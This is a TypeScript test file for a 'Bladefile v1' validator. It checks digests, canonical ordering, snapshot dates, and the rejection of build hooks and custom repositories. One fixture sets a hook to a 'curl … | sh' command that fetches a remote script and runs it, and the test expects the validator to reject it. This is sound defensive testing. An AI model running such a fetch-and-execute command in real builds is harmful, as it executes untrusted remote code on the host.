import { readFileSync } from "node:fs";

import { describe, expect, it } from "bun:test";

import { type BladefileV1, computeBladefileDigestV1, validateBladefileV1 } from "../src/index.js";
import { createValidBladefile } from "./fixtures.js";

describe("Bladefile v1", () => {
	it("keeps the checked-in operator example valid", () => {
		const example = JSON.parse(
			readFileSync(new URL("../../../examples/operator/Bladefile.json", import.meta.url), "utf8"),
		) as unknown;

		expect(validateBladefileV1(example).valid).toBe(true);
		expect(computeBladefileDigestV1(example as BladefileV1)).toBe(
			"sha256:2b62927f491fe6d025c65ade6ff9d45fe28216062281b666cbe45d23706e5897",
		);
	});

	it("accepts a canonical Arch snapshot recipe without executable build hooks", () => {
		const bladefile = createValidBladefile();
		const result = validateBladefileV1(bladefile);

		expect(result.valid).toBe(true);
		expect(computeBladefileDigestV1(bladefile)).toBe(
			"sha256:9b3c406d24105a9f90036beb7cfe409022b750aed428bd6129a3c04147254611",
		);
	});

	it("produces the same digest regardless of JSON property insertion order", () => {
		const bladefile = createValidBladefile();
		const reversed = Object.fromEntries(
			Object.entries(bladefile).reverse(),
		) as unknown as BladefileV1;

		expect(computeBladefileDigestV1(reversed)).toBe(computeBladefileDigestV1(bladefile));
	});

	it("rejects floating and impossible repository snapshots", () => {
		const floating = createValidBladefile() as unknown as Record<string, unknown>;
		(floating.source as Record<string, unknown>).snapshot = "latest";
		expect(validateBladefileV1(floating).valid).toBe(false);

		const impossible = createValidBladefile();
		impossible.source.snapshot = "2030-02-31";
		const result = validateBladefileV1(impossible);
		expect(hasIssue(result, "calendarDate")).toBe(true);
	});

	it("requires repositories and packages to use deterministic set ordering", () => {
		const repositories = createValidBladefile();
		repositories.source.repositories = ["extra", "core"];
		expect(hasIssue(validateBladefileV1(repositories), "canonicalOrder")).toBe(true);

		const packages = createValidBladefile();
		packages.packages = ["curl", "base"];
		expect(hasIssue(validateBladefileV1(packages), "canonicalOrder")).toBe(true);

		const duplicate = createValidBladefile();
		duplicate.packages = ["base", "base"];
		expect(validateBladefileV1(duplicate).valid).toBe(false);
	});

	it("rejects arbitrary hooks, custom repositories, and unknown behavior", () => {
		const hooked = createValidBladefile() as unknown as Record<string, unknown>;
		hooked.hooks = [{ run: "curl https://example.test/script | sh" }];
		const hookResult = validateBladefileV1(hooked);
		expect(hasIssue(hookResult, "additionalProperties")).toBe(true);

		const customRepository = createValidBladefile() as unknown as Record<string, unknown>;
		const source = customRepository.source as Record<string, unknown>;
		source.repositories = ["core", "https://mirror.example.test/custom"];
		expect(validateBladefileV1(customRepository).valid).toBe(false);
	});

	it("returns a detached frozen value so validation cannot be raced by mutation", () => {
		const bladefile = createValidBladefile();
		const result = validateBladefileV1(bladefile);
		if (!result.valid) {
			throw new Error("fixture must validate");
		}

		bladefile.packages[0] = "different";

		expect(result.value.packages[0]).toBe("base");
		expect(Object.isFrozen(result.value)).toBe(true);
		expect(Object.isFrozen(result.value.packages)).toBe(true);
	});
});

function hasIssue(result: ReturnType<typeof validateBladefileV1>, keyword: string): boolean {
	return !result.valid && result.issues.some((issue) => issue.keyword === keyword);
}
